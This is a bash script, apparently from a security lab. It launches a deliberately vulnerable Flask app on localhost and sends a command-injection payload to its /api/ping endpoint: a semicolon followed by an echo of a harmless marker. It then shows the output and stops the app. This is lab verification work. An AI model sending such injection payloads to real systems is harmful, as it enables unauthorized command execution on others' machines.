#!/usr/bin/env bash
# re-show the END of the command-injection reply from the vulnerable app (127.0.0.1:5050 only); new log/db/pid names, nothing overwritten
cd "$HOME/openant-lab"
NETOPS_DB_PATH="$PWD/out/netops_vuln_recheck.db" DEVICES_JSON="$PWD/testdata/devices.json" PORT=5050 \
  setsid nohup ./venv/bin/python lab/app_vuln/app.py > out/flask_vuln_recheck.log 2>&1 < /dev/null &
P=$!
for i in $(seq 1 30); do curl -sf "http://127.0.0.1:5050/api/status?name=core-rtr-01.lab.test" >/dev/null && break; sleep 0.5; done
echo "[4] /api/ping host=127.0.0.1; echo lab-marker-ok   (last 3 lines of the JSON output field)"
curl -s -G http://127.0.0.1:5050/api/ping --data-urlencode "host=127.0.0.1; echo lab-marker-ok" \
  | python3 -c 'import json,sys; print("\n".join(json.load(sys.stdin)["output"].strip().splitlines()[-3:]))'
kill $P; sleep 1; ss -ltn | grep -q ":5050 " && echo "still listening" || echo "app stopped"
